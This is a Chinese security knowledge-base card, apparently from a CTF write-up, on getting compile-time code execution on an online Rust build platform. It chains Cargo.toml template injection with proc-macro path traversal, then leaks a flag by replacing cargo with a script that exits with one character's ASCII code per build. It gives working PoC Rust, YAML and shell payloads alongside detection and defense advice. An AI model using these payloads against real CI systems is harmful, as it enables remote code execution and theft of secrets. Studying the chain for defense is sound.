---
id: cloud-cicd-rust-proc-macro-path-traversal-compile-time-rce
title: Rust 在线编译平台 Cargo.toml 模板注入 + proc-macro 路径穿越：编译期执行命令并替换 cargo 用退出码外带 flag
type: scenario
domain: cloud
path: cloud/ci-cd
technique: cargo-toml-template-injection-proc-macro-path-traversal
tags:
- rust
- cargo
- proc-macro
- compile-time
- template-injection
- path-traversal
- rce
- ci-cd
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1033
  verified_at: '2026-12-10T07:38:29+08:00'
  notes: 已对照原文核对：format!拼接Cargo.toml模板未转义description→注入[lib] proc-macro=true与path穿越引用JobA的main.rs→编译期执行；替换可写cargo为按字符exit ASCII的脚本经构建失败码外带flag，PoC与原文一致；该卡与build脚本卡(cloud-cicd-rust-cargo-build-script-compile-time-rce)在注入点/触发与利用链上不同，并列保留合理；原文无组件版本，未设affected_versions正确；未执行PoC
url: /docs/cloud/ci-cd/cloud-cicd-rust-proc-macro-path-traversal-compile-time-rce/
draft: false
kb_aliases:
- Cargo.toml format! 注入
- description 注入 proc-macro
- proc-macro = true path 穿越
- Rust Action CTF
- 替换 cargo 退出码外带 flag
- 编译错误码外带
---

## 一句话结论

在线 Rust 编译平台用 `format!` 把用户字段（如 `description`）直接拼进 Cargo.toml 模板且未转义时，可注入 `[lib] proc-macro = true` 与 `path = "../../../app/jobs/<JobA>/files/main.rs"`；编译第二个 Job 时 Cargo 会把第一个 Job 上传的 main.rs 当作过程宏编译并执行其代码，实现编译期命令执行；随后把可写的 cargo 替换为逐字符读取 `/flag`、以字符 ASCII 作为退出码的脚本，反复构建即可通过退出码外带整个 flag。

## 原理

- **过程宏是编译期程序**：`[lib] proc-macro = true` 声明过程宏 crate，`path` 指向的任意 `.rs` 文件会被 Cargo 直接交给 rustc 编译，即使该文件不符合标准项目结构也可以；下游 crate 调用该宏时，编译器进程加载并执行宏内部代码，形成编译期代码执行（无需运行产物）。
- **模板注入**：平台把 job 的 name/version/edition/description 用 `format!(include_str!("../templates/Cargo.toml.tpl"), ...)` 拼成 Cargo.toml，`description` 未做 TOML 转义/换行过滤。用 YAML 的块标量写入多行内容即可注入新的 TOML 段，覆盖 `[lib]` 配置。
- **文件限制绕过**：平台仅允许操作 `main.rs`，但 `path` 字段不受限制；Job 文件位于 `app/jobs/<JobA_ID>/files/`，Job B 用 `../` 穿越即可引用 Job A 的 main.rs，绕过“只能操作自己 main.rs”的限制并跨 Job 复用代码。
- **退出码外带**：过程宏已获得代码执行；若平台只回传构建成功/失败状态、无命令输出通道，就把它可写的 cargo（原文环境权限 777）替换成 shell 脚本：读取 `/flag` 第 idx 字符，`exit` 该字符的 ASCII 值，每次构建泄露一个字符，用 `/tmp` 文件保存进度，循环构建即还原完整 flag。
- **为什么成立**：安全检查只限制“可操作文件名”和“允许执行的命令（cargo build）”，没有限制 Cargo.toml 内容、path 目标与编译期执行能力；而 Cargo 的构建模型本质就是在编译阶段运行用户可控代码。

## 触发条件

- 平台用字符串模板拼接用户可控字段生成 Cargo.toml，且未做 TOML 转义（本例 `description`）。
- 平台允许上传并多次构建多个 Job，Job 文件路径可预测/可枚举。
- Cargo.toml 的 `path` 未限制在 Job 目录内、未做规范化校验。
- 构建环境含 /flag 等敏感数据，且 cargo 等工具链文件可写（原文为 777）。
- 平台仅暴露构建状态/退出码，没有产物内容回显通道（退出码外带的前提）。

## 利用步骤

1. 上传 Job A：`files` 只放 `main.rs`，内容定义 `#[proc_macro]` 函数并在宏体内用 `std::process::Command` 执行命令（原文为 `/bin/bash -c /readflag`），把输出拼进生成的函数源码返回。Job A 自身构建失败无妨，文件已落盘。
2. 上传 Job B：`files` 只放 `main.rs`（可调用宏或为空），在 `description` 中用块标量注入 `[lib] proc-macro = true` 与 `path = "../../../../../../app/jobs/<JobA_ID>/files/main.rs"`。
3. 运行 Job B 的 `cargo build --release`：Cargo 把 Job A 的 main.rs 编译为 Job B 的过程宏并执行，宏体内的命令在构建机上运行。
4. 在宏体内把 cargo 替换为 shell 脚本：读取 `/flag`，按 `/tmp/state.txt` 记录的索引取一个字符，`exit` 该字符 ASCII；同时索引 +1。
5. 反复触发构建，收集每次的退出码（构建失败码），按顺序转字符即得完整 flag。

## PoC

Job A（过程宏定义，文件名为 main.rs 也有效）：

```rust
use proc_macro::TokenStream;
use std::process::Command;

#[proc_macro]
pub fn execute_command(_item: TokenStream) -> TokenStream {
    let output = Command::new("/bin/bash")
        .args(&["-c", "/readflag"])
        .output()
        .unwrap()
        .stdout;
    let s = String::from_utf8(output).unwrap();
    format!("fn get_flag() -> String {{ \"{}\".to_string() }}", s)
        .parse()
        .unwrap()
}
```

Job B（description 注入，YAML 块标量）：

```yaml
job:
  name: macro-executor
  mode: release
  config:
    name: macro-executor
    version: "0.1.0"
    edition: "2021"
    description: |-
      [lib]
      proc-macro = true
      path = "../../../../../../app/jobs/<JobA_ID>/files/main.rs"
  files:
    - main.rs
  run: cargo build --release
```

退出码外带的 cargo 替换脚本（原文）：

```shell
#!/bin/sh
STATE="/tmp/state.txt"
if [ ! -f "$STATE" ]; then
    echo 0 > "$STATE"
fi
FLAG=$(cat /flag)
IDX=$(cat "$STATE")
CHAR=$(echo "$FLAG" | cut -c$((IDX + 1)))
if [ -z "$CHAR" ]; then
    exit 255
fi
ASCII=$(printf "%d" "'$CHAR")
NEXT_IDX=$((IDX + 1))
echo "$NEXT_IDX" > "$STATE"
exit $ASCII
```

## 变体与关联

- 平台允许自行编写 Cargo.toml 时无需模板注入，直接写 `[lib] proc-macro = true` + `path` 指向任意 rs 文件即可，见 [[cloud-cicd-rust-cargo-build-script-compile-time-rce]]（build 脚本同为编译期执行）。
- 退出码作为单字符 oracle 的通用思路见 [[ctf-reverse-exit-code-index-oracle-byte-brute]]（逆向题）与 [[binary-pwn-sandbox-escape-chroot-openat-fd-exit-status-sidechannel]]（沙箱侧信道）；本卡是其“替换编译器/构建工具”的编译平台变体。
- 路径穿越类构建配置注入可对照 [[cloud-cicd-java-annotation-processor-compile-rce]]（Java 编译期执行）。

## 检测与防御

- 检测：Cargo.toml 的 `description` 等字段含换行/TOML 段落；生成后的 Cargo.toml 出现 `[lib] proc-macro` 或指向 job 目录外的 `path`；构建进程加载其他 job 目录文件；构建退出码连续变化且与源码无关；cargo/rustc 二进制哈希变化。
- 防御：用序列化器生成 TOML，不要 `format!` 拼用户字段；对 `path` 做规范化并强制限制在 job 目录内；禁用或隔离过程宏/build 脚本（沙箱内无敏感数据、无网络、只读工具链、非 root）；cargo 等工具链设置只读权限；构建容器不存放 flag/凭据并每次重建；监控多次构建的异常退出码序列。
